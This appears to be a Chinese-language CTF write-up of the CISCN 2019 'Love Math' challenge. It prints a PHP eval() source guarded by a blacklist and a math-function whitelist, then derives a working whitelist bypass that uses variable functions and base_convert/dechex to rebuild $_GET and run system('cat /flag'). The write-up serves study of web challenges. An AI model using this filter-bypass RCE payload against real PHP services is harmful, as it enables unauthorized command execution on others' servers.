---
title: "[CISCN 2019 初赛] Love Math：数学函数白名单 + 可变函数构造 $_GET 拿 flag"
date: 2026-12-18 21:15:00 +0800
categories: [CTF竞赛]
tags: [CTF, CISCN, PHP, 可变函数, base_convert, dechex, eval, WP]
---

{% raw %}
CISCN 2019 初赛的 Love Math，一道把 PHP 可变函数和进制转换用得很巧的题。源码对 GET 参数 c 做了三层限制：长度小于 80、过滤空格/引号/反引号/方括号等字符、所有匹配到的标识符必须落在 48 个数学函数白名单里，最后执行 eval('echo '.$content.';')。突破口是 PHP 的可变函数写法（$a = 'dechex'; echo $a(10); 等价于 dechex(10)），以及花括号可以代替方括号取下标。用 base_convert(37907361743, 10, 36) 得到字符串 hex2bin，dechex(1598506324) 得到 5f474554，hex2bin('5f474554') 解出 _GET，赋给 $pi 之后 ($$pi){pi}(($$pi){abs}) 就等价于 $_GET['pi']($_GET['abs'])。完整 payload：?c=$pi=base_convert(37907361743,10,36)(dechex(1598506324));($$pi){pi}(($$pi){abs})&pi=system&abs=cat%20/flag，执行 cat /flag。笔记保留了白名单源码、可变函数铺垫示例、逐步推导和 1 张实操截图。

## [CISCN 2019初赛]Love Math
```
 <?php
error_reporting(0);
//听说你很喜欢数学，不知道你是否爱它胜过爱flag
if(!isset($_GET['c'])){
    show_source(__FILE__);
}else{
    //例子 c=20-1
    $content = $_GET['c'];
    if (strlen($content) >= 80) {
        die("太长了不会算");
    }
    $blacklist = [' ', '\t', '\r', '\n','\'', '"', '`', '\[', '\]'];
    foreach ($blacklist as $blackitem) {
        if (preg_match('/' . $blackitem . '/m', $content)) {
            die("请不要输入奇奇怪怪的字符");
        }
    }
    //常用数学函数http://www.w3school.com.cn/php/php_ref_math.asp
    $whitelist = ['abs', 'acos', 'acosh', 'asin', 'asinh', 'atan2', 'atan', 'atanh', 'base_convert', 'bindec', 'ceil', 'cos', 'cosh', 'decbin', 'dechex', 'decoct', 'deg2rad', 'exp', 'expm1', 'floor', 'fmod', 'getrandmax', 'hexdec', 'hypot', 'is_finite', 'is_infinite', 'is_nan', 'lcg_value', 'log10', 'log1p', 'log', 'max', 'min', 'mt_getrandmax', 'mt_rand', 'mt_srand', 'octdec', 'pi', 'pow', 'rad2deg', 'rand', 'round', 'sin', 'sinh', 'sqrt', 'srand', 'tan', 'tanh'];
    preg_match_all('/[a-zA-Z_\x7f-\xff][a-zA-Z_0-9\x7f-\xff]*/', $content, $used_funcs);
    foreach ($used_funcs[0] as $func) {
        if (!in_array($func, $whitelist)) {
            die("请不要输入奇奇怪怪的函数");
        }
    }
    //帮你算出答案
    eval('echo '.$content.';');
}
```
参数长度进行了限制`<80`
过滤了一些特殊字符，`空格`和`/`也给过滤了
可以利用进制之间的转换来进行替代
补充的知识点
```
$a = 'dechex';
echo $a(10);	// a
```
这种写法叫“可变函数”（variable function）
例子
```
$a = 'strlen';
echo $a('hello');      // 5

$b = 'dechex';
echo $b(255);          // ff

$c = 'sy'.'stem';      // 字符串拼接出来的函数名也行
$c('whoami');          // 等价于 system('whoami')
```
利用以上知识点，尝试构造如下payload：
```
?c=$_GET[a]($_GET[b])&a=system&b=cat /flag
```
```
base_convert(37907361743, 10, 36);		=>		hex2bin
dechex(1598506324);						=>		5f474554
hex2bin('5f474554');					=>		_GET

($$pi){pi}(($$pi){abs}) 				=> 		($_GET){pi}($_GET){abs}  //{}可以代替[]

综上：
$pi = base_convert(37907361743, 10, 36);
$pi = $pi(dechex(1598506324));
echo $pi;	// _GET，即此时的$pi就是_GET
```
payload
```
?c=$pi=base_convert(37907361743,10,36)(dechex(1598506324));($$pi){pi}(($$pi){abs})&pi=system&abs=cat%20/flag
```
![image-20261218211303-fznmrxf](https://toxic1-sudo.github.io/assets/posts/ciscn2019-love-math-variable-function/image-20261218211303-fznmrxf.png)
{% endraw %}
